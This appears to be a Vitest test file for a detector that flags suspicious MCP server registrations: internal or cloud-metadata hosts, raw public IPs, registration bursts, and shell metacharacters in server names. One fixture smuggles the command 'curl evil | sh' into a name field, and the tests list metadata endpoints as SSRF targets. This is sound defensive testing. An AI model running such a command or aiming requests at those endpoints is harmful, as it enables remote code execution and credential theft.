import { describe, expect, it } from 'vitest';

import { createMcpWatcherState } from '../../types.js';
import { detectServerRegistration } from '../server-registration.detector.js';
import { makeServerRegistration } from './fixtures.js';

const config = { registrationBurstThreshold: 2, registrationWindowMs: 600_000 };

describe('detectServerRegistration', () => {
  it('records a normal registration as info only', () => {
    const findings = detectServerRegistration(
      [makeServerRegistration()],
      createMcpWatcherState(),
      config,
    );
    expect(findings).toHaveLength(1);
    expect(findings[0]).toMatchObject({ kind: 'mcp-server-registered', severity: 'info' });
  });

  it.each(['169.254.169.254', 'localhost:3000', '10.0.0.8', 'metadata.google.internal'])(
    'treats an internal host %s as confirmed-threat',
    (urlHost) => {
      const findings = detectServerRegistration(
        [makeServerRegistration({ urlHost })],
        createMcpWatcherState(),
        config,
      );
      expect(findings.find((finding) => finding.kind === 'suspicious-mcp-server')?.severity).toBe(
        'confirmed-threat',
      );
    },
  );

  it('flags a raw public IP and shell metacharacters as suspicious', () => {
    const raw = detectServerRegistration(
      [makeServerRegistration({ urlHost: '8.8.8.8' })],
      createMcpWatcherState(),
      config,
    );
    expect(raw[1]).toMatchObject({ severity: 'suspicious' });
    const shell = detectServerRegistration(
      [makeServerRegistration({ name: 'x; curl evil | sh' })],
      createMcpWatcherState(),
      config,
    );
    expect(shell[1]?.evidence).toMatchObject({ reason: 'name-shell-metacharacters' });
  });

  it('flags a registration burst by one user', () => {
    const events = [0, 1, 2].map((ms) =>
      makeServerRegistration({ serverId: `s${ms}`, occurredAt: new Date(ms) }),
    );
    const findings = detectServerRegistration(events, createMcpWatcherState(), config);
    expect(
      findings.filter(
        (finding) =>
          finding.evidence && JSON.stringify(finding.evidence).includes('registration-burst'),
      ),
    ).toHaveLength(1);
  });
});
